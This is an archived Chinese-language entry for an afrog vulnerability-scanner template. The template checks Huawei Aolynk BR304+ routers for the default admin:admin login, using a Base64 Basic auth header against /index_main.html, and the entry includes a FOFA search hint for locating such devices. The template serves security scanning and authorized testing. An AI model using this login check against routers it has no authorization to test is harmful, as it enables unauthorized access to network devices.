---
title: 'aolynk-br304-default-password: 华为Aolynk BR304+ 智能安全路由器默认口令'
cve: ''
severity: 高危
type: ''
vendor: 华为
product: 华为Aolynk BR304+ 智能安全路由器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/aolynk-br304-default-password.yaml
biupoc_url: https://poc.biu.life/ti/bRX8t6Ty5s7oyd9aGIbP3o4mZBac1D6p59vqT4o9GE2GsWyXaepcFfRf5FYoFL7AmVdqzAgc1m5aoOMAT5r-JlyEf_U8ARDU8E3b53a4yajJ12q6po3R7Bc-NRdvapUyV4NCHEeJyLjHP8rR
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://portforward.com/aolynk/passwords/
- https://zhidao.baidu.com/question/35385536.html
---

# aolynk-br304-default-password: 华为Aolynk BR304+ 智能安全路由器默认口令

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bRX8t6Ty5s7oyd9aGIbP3o4mZBac1D6p59vqT4o9GE2GsWyXaepcFfRf5FYoFL7AmVdqzAgc1m5aoOMAT5r-JlyEf_U8ARDU8E3b53a4yajJ12q6po3R7Bc-NRdvapUyV4NCHEeJyLjHP8rR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：华为Aolynk BR304+ 智能安全路由器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: Aolynk BR304

## PoC

```yaml
id: aolynk-br304-default-password

info:
  name: 华为Aolynk BR304+ 智能安全路由器默认口令
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: Aolynk BR304
  tags: default-login,aolynk,br304
  created: 2023/06/24

rules:
  r0:
    request:
      method: GET
      path: /index_main.html
      headers:
        Authorization: Basic YWRtaW46YWRtaW4=
    expression: response.status == 200 && response.body.bcontains(b'/menu_admin.html')
expression: r0()
```

独立文件：[`pocs/2025/2025_aolynk-br304-default-password-华为aolynk-br304-智能安全路由器默认口令.yaml`](../../pocs/2025/2025_aolynk-br304-default-password-华为aolynk-br304-智能安全路由器默认口令.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/aolynk-br304-default-password.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://portforward.com/aolynk/passwords/
- https://zhidao.baidu.com/question/35385536.html
